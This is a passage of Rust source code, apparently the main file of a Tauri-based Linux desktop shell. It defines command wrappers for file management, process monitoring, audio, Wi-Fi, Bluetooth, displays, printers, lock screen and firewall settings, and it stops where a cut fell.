mod disk_analyzer;
mod fs_engine;
mod ipc_control;
mod linux_audio_studio;
mod linux_bluetooth;
mod linux_displays;
mod linux_perf;
mod linux_printers;
mod linux_security;
mod linux_system_settings;
mod lock_screen;
mod quick_controls;
mod shell_hud;
mod sys_monitor;
mod taskbar_v2;

use disk_analyzer::{
    find_duplicates_sync, scan_disk_sync, scan_safe_temp_clean_sync, CleanCategory, DiskScanResult,
    DuplicateReport, ScanCancelState,
};
use fs_engine::{
    compute_folder_size_sync, create_folder_sync, delete_to_trash_sync, fuzzy_search_sync,
    get_drives, get_quick_access, list_directory_sync, open_with_default_sync, preview_file_sync,
    rename_item_sync, reveal_in_explorer_sync, DirListing, DriveInfo, FilePreview, QuickAccessItem,
    SearchHit,
};
use linux_audio_studio::{
    get_audio_studio_snapshot_linux, set_app_session_audio_linux, set_channel_balance_linux,
    set_mic_state_linux, write_eq_preset_linux, AudioStudioSnapshot,
};
use linux_bluetooth::{
    bluetooth_device_action_linux, get_bluetooth_overview_linux, scan_bluetooth_devices_linux,
    set_bluetooth_discoverable_linux, set_bluetooth_power_linux, BluetoothOverview,
};
use linux_displays::{
    apply_display_layout_linux, apply_saved_display_layout_if_exists, confirm_display_layout_linux,
    get_display_overview_linux, revert_display_layout_linux, set_night_light_linux,
    set_output_brightness_linux, DisplayLayoutApply, DisplayOverview, DisplaySafetyState,
};
use linux_perf::{
    reset_xrandr_gamma_linux, set_display_refresh_rate_linux, ColorGradeParams,
    KeyboardBacklightConfig, LinuxPerfConfig, LinuxPerfState, LinuxPerfTelemetry, PerfScenario,
    TabLinkItem, ThermalPolicy,
};
use linux_printers::{
    add_printer_linux, cancel_print_job_linux, discover_printers_linux,
    get_printers_overview_linux, print_test_page_linux, remove_printer_linux,
    set_default_printer_linux, DiscoveredPrinter, PrintersOverview,
};
use linux_security::{
    add_ufw_rule_linux, change_linux_password_linux, check_apt_updates_linux,
    delete_ufw_rule_linux, get_security_overview_linux, get_ufw_status_linux,
    run_apt_security_upgrade_linux, set_sshd_enabled_linux, set_ufw_default_policies_linux,
    set_ufw_enabled_linux, set_unattended_upgrades_linux, sync_ufw_privileged_linux,
    AptUpdateSummary, SecurityOverview, UfwRuleRequest, UfwStatus,
};
use linux_system_settings::{
    apply_input_settings_linux, get_default_apps_linux, get_gtk_theme_settings_linux,
    get_input_settings_linux, get_network_advanced_linux, get_time_and_about_linux,
    launch_ime_config_linux, list_autostart_entries_linux, open_fallback_tool_linux,
    remove_autostart_entry_linux, save_gtk_theme_settings_linux, set_airplane_mode_linux,
    set_connection_dns_linux, set_default_app_linux, set_hostname_linux, set_ntp_enabled_linux,
    set_timezone_linux, toggle_autostart_entry_linux, toggle_nm_connection_linux, AutostartEntry,
    DefaultAppsOverview, GtkThemeSettings, InputSettingsOverview, NetworkAdvancedOverview,
    TimeAndSystemAbout,
};
use lock_screen::{
    get_lock_public_state_sync, get_system_idle_seconds_linux, load_lock_config_sync,
    save_lock_settings_sync, set_lock_auth_mode_sync, set_lock_pin_sync, sync_linux_lock_wallpaper,
    verify_lock_credential_sync, LockIdleState, LockPublicState,
};
use quick_controls::{
    connect_wifi_sync, disconnect_wifi_sync, get_audio_overview_linux, get_wifi_overview_sync,
    set_brightness_linux, set_default_audio_device_linux, set_master_mute_linux,
    set_master_volume_linux, AudioOverview, WifiOverview,
};
use shell_hud::{
    activate_window_linux, apply_silk_wallpaper_linux, collapse_island_manual,
    focus_main_and_switch, get_active_window_title_linux, get_hud_status_impl, hide_audio_flyout,
    hide_calendar_flyout, hide_notch_drawer, hide_perf_bento, hide_quick_flyout,
    hide_tray_overflow, hide_wifi_flyout, is_lock_curtain_visible, launch_target_sync,
    list_installed_apps_sync, list_open_windows_linux, log_line, open_quick_flyout,
    quick_file_search_sync, reposition_all_hud_windows, set_autostart_linux,
    set_desktop_bundle_linux, set_lock_curtain_visible, set_spotlight_visible,
    sync_corner_pills_visibility, sync_island_fullscreen_state, system_power_action_linux,
    toggle_audio_flyout, toggle_calendar_flyout, toggle_hud_window_impl, toggle_notch_drawer,
    toggle_perf_bento, toggle_spotlight_from_hotkey, toggle_tray_overflow, toggle_wifi_flyout,
    BackdropState, HudStatus, InstalledApp, OpenWindowItem,
};
use std::sync::atomic::Ordering;
use sys_monitor::{
    get_mini_telemetry, get_snapshot, kill_process_by_pid, set_process_priority_linux,
    MiniTelemetry, MonitorState, SystemSnapshot,
};
use taskbar_v2::{
    get_workspaces_linux, list_background_apps_sync, list_pinned_taskbar_apps_sync,
    load_island_config_sync, quit_background_app_sync, save_island_config_sync,
    switch_workspace_linux, BackgroundAppItem, IslandConfig, PinnedAppItem, WorkspaceInfo,
};
use tauri::{AppHandle, Emitter, Manager, State, WebviewWindow};
use tauri_plugin_global_shortcut::{Code, GlobalShortcutExt, Modifiers, Shortcut, ShortcutState};

// ================= FILE EXPLORER COMMANDS =================

#[tauri::command]
fn cmd_get_drives() -> Vec<DriveInfo> {
    get_drives()
}

#[tauri::command]
fn cmd_get_quick_access() -> Vec<QuickAccessItem> {
    get_quick_access()
}

#[tauri::command]
async fn cmd_list_directory(path: String, show_hidden: bool) -> Result<DirListing, String> {
    tokio::task::spawn_blocking(move || list_directory_sync(path, show_hidden))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_preview_file(path: String) -> Result<FilePreview, String> {
    tokio::task::spawn_blocking(move || preview_file_sync(path))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_fuzzy_search(
    root: String,
    query: String,
    max_results: Option<usize>,
) -> Result<Vec<SearchHit>, String> {
    let limit = max_results.unwrap_or(50);
    tokio::task::spawn_blocking(move || fuzzy_search_sync(root, query, limit))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_folder_size(path: String) -> Result<(u64, u64), String> {
    tokio::task::spawn_blocking(move || compute_folder_size_sync(path))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
fn cmd_create_folder(parent: String, name: String) -> Result<String, String> {
    create_folder_sync(parent, name)
}

#[tauri::command]
fn cmd_rename_item(path: String, new_name: String) -> Result<String, String> {
    rename_item_sync(path, new_name)
}

#[tauri::command]
fn cmd_delete_to_trash(paths: Vec<String>) -> Result<usize, String> {
    delete_to_trash_sync(paths)
}

#[tauri::command]
fn cmd_open_item(path: String) -> Result<(), String> {
    open_with_default_sync(path)
}

#[tauri::command]
fn cmd_reveal_in_explorer(path: String) -> Result<(), String> {
    reveal_in_explorer_sync(path)
}

// ================= TASK MANAGER COMMANDS =================

#[tauri::command]
async fn cmd_system_snapshot(state: State<'_, MonitorState>) -> Result<SystemSnapshot, String> {
    get_snapshot(&state)
}

#[tauri::command]
fn cmd_mini_telemetry(state: State<'_, MonitorState>) -> Result<MiniTelemetry, String> {
    let active = get_active_window_title_linux();
    get_mini_telemetry(&state, active)
}

#[tauri::command]
fn cmd_kill_process(state: State<'_, MonitorState>, pid: u32) -> Result<bool, String> {
    kill_process_by_pid(&state, pid)
}

#[tauri::command]
fn cmd_set_priority(pid: u32, level: String) -> Result<(), String> {
    set_process_priority_linux(pid, level)
}

// ================= DISK ANALYZER COMMANDS =================

#[tauri::command]
async fn cmd_scan_disk(
    app: AppHandle,
    cancel_state: State<'_, ScanCancelState>,
    root_path: String,
) -> Result<DiskScanResult, String> {
    let cancel = cancel_state.0.clone();
    tokio::task::spawn_blocking(move || scan_disk_sync(&app, cancel, root_path))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
fn cmd_cancel_disk_scan(cancel_state: State<'_, ScanCancelState>) {
    cancel_state.0.store(true, Ordering::SeqCst);
}

#[tauri::command]
async fn cmd_find_duplicates(
    root_path: String,
    min_size_bytes: Option<u64>,
) -> Result<DuplicateReport, String> {
    let min_sz = min_size_bytes.unwrap_or(512 * 1024);
    tokio::task::spawn_blocking(move || find_duplicates_sync(root_path, min_sz))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_scan_temp_clean() -> Result<Vec<CleanCategory>, String> {
    tokio::task::spawn_blocking(scan_safe_temp_clean_sync)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

// ================= ZEN NOTCH DESKTOP SHELL & UNIVERSAL PERFORMANCE COMMANDS =================

#[tauri::command]
async fn cmd_reveal_hud(window: WebviewWindow) {
    let label = window.label().to_string();
    let cfg = load_island_config_sync();
    match label.as_str() {
        "island" => {
            let _ = window.show();
            let _ = window.set_always_on_top(true);
        }
        "corner_ws" => {
            if cfg.show_workspaces {
                let _ = window.show();
            }
            let _ = window.set_always_on_top(true);
        }
        "corner_tel" => {
            if cfg.show_telemetry_pill {
                let _ = window.show();
            }
            let _ = window.set_always_on_top(true);
        }
        "desktop_clock" => {
            let _ = window.show();
            let _ = window.set_always_on_bottom(true);
        }
        _ => {}
    }
}

#[tauri::command]
async fn cmd_toggle_notch_drawer(app: AppHandle) -> Result<bool, String> {
    toggle_notch_drawer(&app)
}

#[tauri::command]
async fn cmd_hide_notch_drawer(app: AppHandle) {
    hide_notch_drawer(&app);
}

#[tauri::command]
async fn cmd_get_workspaces() -> Result<WorkspaceInfo, String> {
    tokio::task::spawn_blocking(get_workspaces_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_switch_workspace(index: usize) -> Result<(), String> {
    tokio::task::spawn_blocking(move || switch_workspace_linux(index))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_toggle_perf_bento(app: AppHandle) -> Result<bool, String> {
    toggle_perf_bento(&app)
}

#[tauri::command]
async fn cmd_hide_perf_bento(app: AppHandle) {
    hide_perf_bento(&app);
}

#[tauri::command]
async fn cmd_perf_get_config(state: State<'_, LinuxPerfState>) -> Result<LinuxPerfConfig, String> {
    Ok(state.get_config())
}

#[tauri::command]
async fn cmd_perf_get_telemetry(
    state: State<'_, LinuxPerfState>,
) -> Result<LinuxPerfTelemetry, String> {
    let st = state.inner().clone();
    tokio::task::spawn_blocking(move || st.get_telemetry())
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_perf_apply_scenario(
    state: State<'_, LinuxPerfState>,
    scenario_id: String,
) -> Result<LinuxPerfConfig, String> {
    let st = state.inner().clone();
    tokio::task::spawn_blocking(move || st.apply_scenario(&scenario_id))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_perf_set_power_profile(
    state: State<'_, LinuxPerfState>,
    profile: u8,
) -> Result<LinuxPerfConfig, String> {
    let st = state.inner().clone();
    tokio::task::spawn_blocking(move || st.set_power_profile(profile))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_perf_set_power_tuning(
    state: State<'_, LinuxPerfState>,
    governor: String,
    turbo_boost: bool,
    max_cpu_pct: u8,
    battery_limit: u8,
) -> Result<LinuxPerfConfig, String> {
    let st = state.inner().clone();
    tokio::task::spawn_blocking(move || {
        st.set_power_tuning(governor, turbo_boost, max_cpu_pct, battery_limit)
    })
    .await
    .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_perf_set_thermal_policy(
    state: State<'_, LinuxPerfState>,
    policy: ThermalPolicy,
) -> Result<LinuxPerfConfig, String> {
    state.set_thermal_policy(policy)
}

#[tauri::command]
async fn cmd_perf_set_refresh_rate(hz: u32) -> Result<u32, String> {
    tokio::task::spawn_blocking(move || set_display_refresh_rate_linux(hz))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_perf_apply_color_grade(
    state: State<'_, LinuxPerfState>,
    params: ColorGradeParams,
) -> Result<LinuxPerfConfig, String> {
    let st = state.inner().clone();
    tokio::task::spawn_blocking(move || st.apply_color_grade(params))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_perf_reset_color_grade(
    state: State<'_, LinuxPerfState>,
) -> Result<LinuxPerfConfig, String> {
    let st = state.inner().clone();
    tokio::task::spawn_blocking(move || st.reset_color_grade())
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_perf_apply_keyboard(
    state: State<'_, LinuxPerfState>,
    kb: KeyboardBacklightConfig,
) -> Result<LinuxPerfConfig, String> {
    let st = state.inner().clone();
    tokio::task::spawn_blocking(move || st.apply_keyboard(kb))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_perf_open_scenario_tabs(
    state: State<'_, LinuxPerfState>,
    scenario_id: String,
) -> Result<usize, String> {
    state.open_scenario_tabs(&scenario_id)
}

#[tauri::command]
async fn cmd_perf_save_automation(
    state: State<'_, LinuxPerfState>,
    scenario_id: String,
    auto_open_tabs: bool,
    tabs: Vec<TabLinkItem>,
    auto_switch_games: bool,
    restore_after_game: bool,
    game_processes: Vec<String>,
) -> Result<LinuxPerfConfig, String> {
    state.save_automation_and_tabs(
        scenario_id,
        auto_open_tabs,
        tabs,
        auto_switch_games,
        restore_after_game,
        game_processes,
    )
}

#[tauri::command]
async fn cmd_perf_upsert_scenario(
    state: State<'_, LinuxPerfState>,
    scenario: PerfScenario,
) -> Result<LinuxPerfConfig, String> {
    state.upsert_custom_scenario(scenario)
}

#[tauri::command]
async fn cmd_perf_delete_scenario(
    state: State<'_, LinuxPerfState>,
    id: String,
) -> Result<LinuxPerfConfig, String> {
    state.delete_custom_scenario(&id)
}

#[tauri::command]
async fn cmd_audio_studio_snapshot() -> Result<AudioStudioSnapshot, String> {
    tokio::task::spawn_blocking(get_audio_studio_snapshot_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_audio_set_balance(balance: f32) -> Result<(), String> {
    tokio::task::spawn_blocking(move || set_channel_balance_linux(balance))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_audio_set_mic(volume: Option<u8>, mute: Option<bool>) -> Result<(), String> {
    tokio::task::spawn_blocking(move || set_mic_state_linux(volume, mute))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_audio_set_app_session(
    pid: u32,
    volume: Option<u8>,
    mute: Option<bool>,
) -> Result<(), String> {
    tokio::task::spawn_blocking(move || set_app_session_audio_linux(pid, volume, mute))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_audio_apply_eq(
    state: State<'_, LinuxPerfState>,
    preset: String,
    bands_db: Vec<f64>,
) -> Result<bool, String> {
    let mut arr = [0.0f64; 10];
    for (i, v) in bands_db.into_iter().take(10).enumerate() {
        arr[i] = v.clamp(-12.0, 12.0);
    }
    if let Ok(mut g) = state.0.lock() {
        g.config.eq_preset = preset;
        g.config.eq_bands_db = arr;
        let _ = linux_perf::save_perf_config(&g.config);
    }
    write_eq_preset_linux(&arr)
}

#[tauri::command]
async fn cmd_audio_open_mixer() -> Result<(), String> {
    launch_target_sync("pavucontrol".into())
}

#[tauri::command]
async fn cmd_audio_open_eq() -> Result<(), String> {
    launch_target_sync("easyeffects".into())
}

#[tauri::command]
async fn cmd_toggle_wifi_flyout(app: AppHandle) -> Result<bool, String> {
    toggle_wifi_flyout(&app)
}

#[tauri::command]
async fn cmd_hide_wifi_flyout(app: AppHandle) {
    hide_wifi_flyout(&app);
}

#[tauri::command]
async fn cmd_toggle_audio_flyout(app: AppHandle) -> Result<bool, String> {
    toggle_audio_flyout(&app)
}

#[tauri::command]
async fn cmd_hide_audio_flyout(app: AppHandle) {
    hide_audio_flyout(&app);
}

#[tauri::command]
async fn cmd_toggle_calendar_flyout(app: AppHandle) -> Result<bool, String> {
    toggle_calendar_flyout(&app)
}

#[tauri::command]
async fn cmd_hide_calendar_flyout(app: AppHandle) {
    hide_calendar_flyout(&app);
}

#[tauri::command]
async fn cmd_open_quick_flyout(app: AppHandle, tab: String) -> Result<bool, String> {
    open_quick_flyout(&app, &tab)
}

#[tauri::command]
async fn cmd_hide_quick_flyout(app: AppHandle) {
    hide_quick_flyout(&app);
}

#[tauri::command]
async fn cmd_get_wifi_overview(rescan: Option<bool>) -> Result<WifiOverview, String> {
    let do_scan = rescan.unwrap_or(false);
    tokio::task::spawn_blocking(move || get_wifi_overview_sync(do_scan))
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_connect_wifi(
    ssid: String,
    password: Option<String>,
    open: Option<bool>,
) -> Result<String, String> {
    let is_open = open.unwrap_or(false);
    tokio::task::spawn_blocking(move || connect_wifi_sync(ssid, password, is_open))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_disconnect_wifi() -> Result<(), String> {
    tokio::task::spawn_blocking(disconnect_wifi_sync)
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_get_audio_overview(include_brightness: Option<bool>) -> Result<AudioOverview, String> {
    let inc_b = include_brightness.unwrap_or(false);
    tokio::task::spawn_blocking(move || get_audio_overview_linux(inc_b))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_set_master_volume(percent: u8) -> Result<u8, String> {
    tokio::task::spawn_blocking(move || set_master_volume_linux(percent))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_set_master_mute(mute: bool) -> Result<bool, String> {
    tokio::task::spawn_blocking(move || set_master_mute_linux(mute))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_set_default_audio_device(device_id: String) -> Result<(), String> {
    tokio::task::spawn_blocking(move || set_default_audio_device_linux(&device_id))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_set_brightness(percent: u8) -> Result<u8, String> {
    tokio::task::spawn_blocking(move || set_brightness_linux(percent))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_open_lock_curtain(app: AppHandle) {
    set_lock_curtain_visible(&app, true);
}

#[tauri::command]
async fn cmd_unlock_curtain(app: AppHandle, pin: Option<String>) -> Result<bool, String> {
    let secret = pin.unwrap_or_default();
    let ok = tokio::task::spawn_blocking(move || verify_lock_credential_sync(&secret))
        .await
        .map_err(|e| format!("Task join error: {}", e))??;
    if ok {
        set_lock_curtain_visible(&app, false);
    }
    Ok(ok)
}

#[tauri::command]
async fn cmd_get_lock_state() -> Result<LockPublicState, String> {
    Ok(get_lock_public_state_sync())
}

#[tauri::command]
async fn cmd_save_lock_settings(
    idle_state: State<'_, LockIdleState>,
    display_name: String,
    show_on_startup: bool,
    idle_minutes: u32,
) -> Result<LockPublicState, String> {
    save_lock_settings_sync(display_name, show_on_startup, idle_minutes, &idle_state.0)
}

#[tauri::command]
async fn cmd_set_lock_pin(new_pin: String) -> Result<LockPublicState, String> {
    set_lock_pin_sync(new_pin)
}

#[tauri::command]
async fn cmd_set_lock_auth_mode(mode: String) -> Result<LockPublicState, String> {
    set_lock_auth_mode_sync(mode)
}

#[tauri::command]
async fn cmd_sync_lock_wallpaper() -> Result<String, String> {
    tokio::task::spawn_blocking(sync_linux_lock_wallpaper)
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_hide_spotlight(app: AppHandle) {
    set_spotlight_visible(&app, false);
}

#[tauri::command]
async fn cmd_get_island_config() -> Result<IslandConfig, String> {
    Ok(load_island_config_sync())
}

#[tauri::command]
async fn cmd_save_island_config(
    app: AppHandle,
    config: IslandConfig,
) -> Result<IslandConfig, String> {
    let saved = save_island_config_sync(config)?;
    sync_corner_pills_visibility(&app, &saved);
    let _ = app.emit("island-config-changed", &saved);
    Ok(saved)
}

#[tauri::command]
async fn cmd_list_pinned_apps(force_rescan: Option<bool>) -> Result<Vec<PinnedAppItem>, String> {
    let force = force_rescan.unwrap_or(false);
    tokio::task::spawn_blocking(move || list_pinned_taskbar_apps_sync(force))
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_list_background_apps() -> Result<Vec<BackgroundAppItem>, String> {
    tokio::task::spawn_blocking(list_background_apps_sync)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_quit_background_app(exe_name: String) -> Result<usize, String> {
    tokio::task::spawn_blocking(move || quit_background_app_sync(exe_name))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_open_native_tray(app: AppHandle) -> Result<(), String> {
    hide_tray_overflow(&app);
    focus_main_and_switch(&app, "settings:apps".into())
}

#[tauri::command]
async fn cmd_toggle_tray_overflow(app: AppHandle) -> Result<bool, String> {
    toggle_tray_overflow(&app)
}

#[tauri::command]
async fn cmd_hide_tray_overflow(app: AppHandle) {
    hide_tray_overflow(&app);
}

#[tauri::command]
async fn cmd_collapse_island(app: AppHandle) {
    collapse_island_manual(&app);
}

#[tauri::command]
async fn cmd_quick_file_search(query: String) -> Result<Vec<SearchHit>, String> {
    tokio::task::spawn_blocking(move || quick_file_search_sync(query))
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_set_backdrop(
    backdrop_state: State<'_, BackdropState>,
    mode: String,
) -> Result<String, String> {
    if let Ok(mut guard) = backdrop_state.0.lock() {
        *guard = mode.clone();
    }
    Ok(mode)
}

#[tauri::command]
async fn cmd_toggle_hud(app: AppHandle, kind: String) -> Result<bool, String> {
    toggle_hud_window_impl(&app, &kind)
}

#[tauri::command]
async fn cmd_set_desktop_bundle(app: AppHandle, enable: bool) -> Result<bool, String> {
    set_desktop_bundle_linux(&app, enable)
}

#[tauri::command]
async fn cmd_apply_silk_wallpaper() -> Result<String, String> {
    apply_silk_wallpaper_linux()
}

#[tauri::command]
async fn cmd_set_autostart(enable: bool) -> Result<bool, String> {
    set_autostart_linux(enable)
}

#[tauri::command]
async fn cmd_get_hud_status(
    app: AppHandle,
    backdrop_state: State<'_, BackdropState>,
) -> Result<HudStatus, String> {
    Ok(get_hud_status_impl(&app, &backdrop_state))
}

#[tauri::command]
async fn cmd_focus_main_module(app: AppHandle, module: String) -> Result<(), String> {
    focus_main_and_switch(&app, module)
}

#[tauri::command]
async fn cmd_list_installed_apps() -> Result<Vec<InstalledApp>, String> {
    tokio::task::spawn_blocking(list_installed_apps_sync)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_list_open_windows() -> Result<Vec<OpenWindowItem>, String> {
    tokio::task::spawn_blocking(list_open_windows_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_activate_window(hwnd: isize) -> Result<(), String> {
    activate_window_linux(hwnd)
}

#[tauri::command]
async fn cmd_system_power(app: AppHandle, action: String) -> Result<(), String> {
    if action == "lock" {
        set_lock_curtain_visible(&app, true);
        return Ok(());
    }
    if action == "settings" {
        return focus_main_and_switch(&app, "settings".into());
    }
    system_power_action_linux(&action)
}

#[tauri::command]
async fn cmd_launch_target(target: String) -> Result<(), String> {
    launch_target_sync(target)
}

#[tauri::command]
async fn cmd_quit_app(app: AppHandle) {
    reset_xrandr_gamma_linux();
    app.exit(0);
}

// ================= STANDALONE DEBIAN SYSTEM SETTINGS (ZERO GNOME/KDE) =================

// --- Multi-Monitor & XRandR Displays ---
#[tauri::command]
async fn cmd_displays_overview(
    safety: State<'_, DisplaySafetyState>,
) -> Result<DisplayOverview, String> {
    let st = safety.inner().clone();
    tokio::task::spawn_blocking(move || get_display_overview_linux(&st))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_displays_apply(
    app: AppHandle,
    safety: State<'_, DisplaySafetyState>,
    layout: DisplayLayoutApply,
    persist_immediately: Option<bool>,
) -> Result<DisplayOverview, String> {
    let st = safety.inner().clone();
    let persist = persist_immediately.unwrap_or(false);
    let res = tokio::task::spawn_blocking(move || apply_display_layout_linux(&st, layout, persist))
        .await
        .map_err(|e| format!("Task join error: {}", e))??;
    reposition_all_hud_windows(&app);
    Ok(res)
}

#[tauri::command]
async fn cmd_displays_confirm(
    app: AppHandle,
    safety: State<'_, DisplaySafetyState>,
    layout: Option<DisplayLayoutApply>,
) -> Result<String, String> {
    let st = safety.inner().clone();
    let res = tokio::task::spawn_blocking(move || confirm_display_layout_linux(&st, layout))
        .await
        .map_err(|e| format!("Task join error: {}", e))??;
    reposition_all_hud_windows(&app);
    Ok(res)
}

#[tauri::command]
async fn cmd_displays_revert(
    app: AppHandle,
    safety: State<'_, DisplaySafetyState>,
) -> Result<DisplayOverview, String> {
    let st = safety.inner().clone();
    let res = tokio::task::spawn_blocking(move || revert_display_layout_linux(&st))
        .await
        .map_err(|e| format!("Task join error: {}", e))??;
    reposition_all_hud_windows(&app);
    Ok(res)
}

#[tauri::command]
async fn cmd_displays_set_night_light(
    safety: State<'_, DisplaySafetyState>,
    enabled: bool,
    kelvin: u32,
) -> Result<(bool, u32), String> {
    let st = safety.inner().clone();
    tokio::task::spawn_blocking(move || set_night_light_linux(&st, enabled, kelvin))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_displays_set_brightness(
    output_name: Option<String>,
    percent: u32,
) -> Result<u32, String> {
    tokio::task::spawn_blocking(move || set_output_brightness_linux(output_name, percent))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

// --- Bluetooth (BlueZ) ---
#[tauri::command]
async fn cmd_bt_overview() -> Result<BluetoothOverview, String> {
    tokio::task::spawn_blocking(get_bluetooth_overview_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_bt_set_power(on: bool) -> Result<BluetoothOverview, String> {
    tokio::task::spawn_blocking(move || set_bluetooth_power_linux(on))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_bt_set_discoverable(on: bool) -> Result<BluetoothOverview, String> {
    tokio::task::spawn_blocking(move || set_bluetooth_discoverable_linux(on))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_bt_scan(duration_secs: Option<u8>) -> Result<BluetoothOverview, String> {
    let secs = duration_secs.unwrap_or(5);
    tokio::task::spawn_blocking(move || scan_bluetooth_devices_linux(secs))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_bt_device_action(mac: String, action: String) -> Result<String, String> {
    tokio::task::spawn_blocking(move || bluetooth_device_action_linux(mac, action))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

// --- Printers & CUPS / mDNS Auto-Discovery ---
#[tauri::command]
async fn cmd_printers_overview() -> Result<PrintersOverview, String> {
    tokio::task::spawn_blocking(get_printers_overview_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_printers_discover() -> Result<Vec<DiscoveredPrinter>, String> {
    tokio::task::spawn_blocking(discover_printers_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_printers_add(name: String, uri: String, driverless: bool) -> Result<String, String> {
    tokio::task::spawn_blocking(move || add_printer_linux(name, uri, driverless))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_printers_remove(name: String) -> Result<String, String> {
    tokio::task::spawn_blocking(move || remove_printer_linux(name))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_printers_set_default(name: String) -> Result<String, String> {
    tokio::task::spawn_blocking(move || set_default_printer_linux(name))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_printers_test_page(name: String) -> Result<String, String> {
    tokio::task::spawn_blocking(move || print_test_page_linux(name))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_printers_cancel_job(job_id: String) -> Result<String, String> {
    tokio::task::spawn_blocking(move || cancel_print_job_linux(job_id))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

// --- Security, UFW Firewall (Inbound & Outbound), APT Patches & Privacy ---
#[tauri::command]
async fn cmd_sec_overview() -> Result<SecurityOverview, String> {
    tokio::task::spawn_blocking(get_security_overview_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_sec_ufw_status() -> Result<UfwStatus, String> {
    tokio::task::spawn_blocking(get_ufw_status_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_sec_ufw_sync_privileged() -> Result<UfwStatus, String> {
    tokio::task::spawn_blocking(sync_ufw_privileged_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sec_ufw_set_enabled(enabled: bool) -> Result<UfwStatus, String> {
    tokio::task::spawn_blocking(move || set_ufw_enabled_linux(enabled))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sec_ufw_set_defaults(incoming: String, outgoing: String) -> Result<UfwStatus, String> {
    tokio::task::spawn_blocking(move || set_ufw_default_policies_linux(incoming, outgoing))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sec_ufw_add_rule(req: UfwRuleRequest) -> Result<String, String> {
    tokio::task::spawn_blocking(move || add_ufw_rule_linux(req))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sec_ufw_delete_rule(rule_num: u32) -> Result<String, String> {
    tokio::task::spawn_blocking(move || delete_ufw_rule_linux(rule_num))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
